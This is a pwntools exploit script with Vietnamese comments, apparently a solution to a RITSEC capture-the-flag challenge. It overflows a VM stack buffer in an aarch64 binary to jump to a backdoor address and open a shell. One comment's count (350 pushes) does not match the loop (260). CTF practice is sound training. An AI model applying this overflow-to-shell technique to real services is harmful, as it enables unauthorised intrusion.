from pwn import *

# Thiết lập context
context.binary = ELF('./fractured_ship', checksec=False)
context.arch = 'aarch64'
context.endian = 'little'

# Kết nối với server CTF (thay IP và Port tương ứng)
p = remote('marauder-might.ctf.ritsec.club', 1739)

# Hoặc nếu chạy local thông qua qemu-aarch64
# p = process(['qemu-aarch64', '-L', '/usr/aarch64-linux-gnu/', './fractured_ship'])
# exec qemu-aarch64-static /app/vm

# 1. Địa chỉ backdoor (không bị randomize do No PIE)
backdoor_addr = 0x400780

# 2. Xây dựng payload
payload = b''

# Số lượng hằng số (4 bytes, little endian)
payload += p32(1)

# Hằng số index 0 (8 bytes) là địa chỉ backdoor
payload += p64(backdoor_addr)

# 3. Chuỗi lệnh Byte code
# Gửi 350 cặp lệnh \x00\x00 để Push liên tục địa chỉ backdoor vào VM stack
# 350 lần push = 2800 byte -> Tràn ra khỏi buffer 2048 byte và đè lên Return Address.
for _ in range(260):
    payload += b'\x00\x00' # OP_CONSTANT 0
    
payload += b'\x01'         # OP_RETURN

print("[+] Sending payload...")
p.send(payload)

# 4. Tương tác với shell
p.interactive()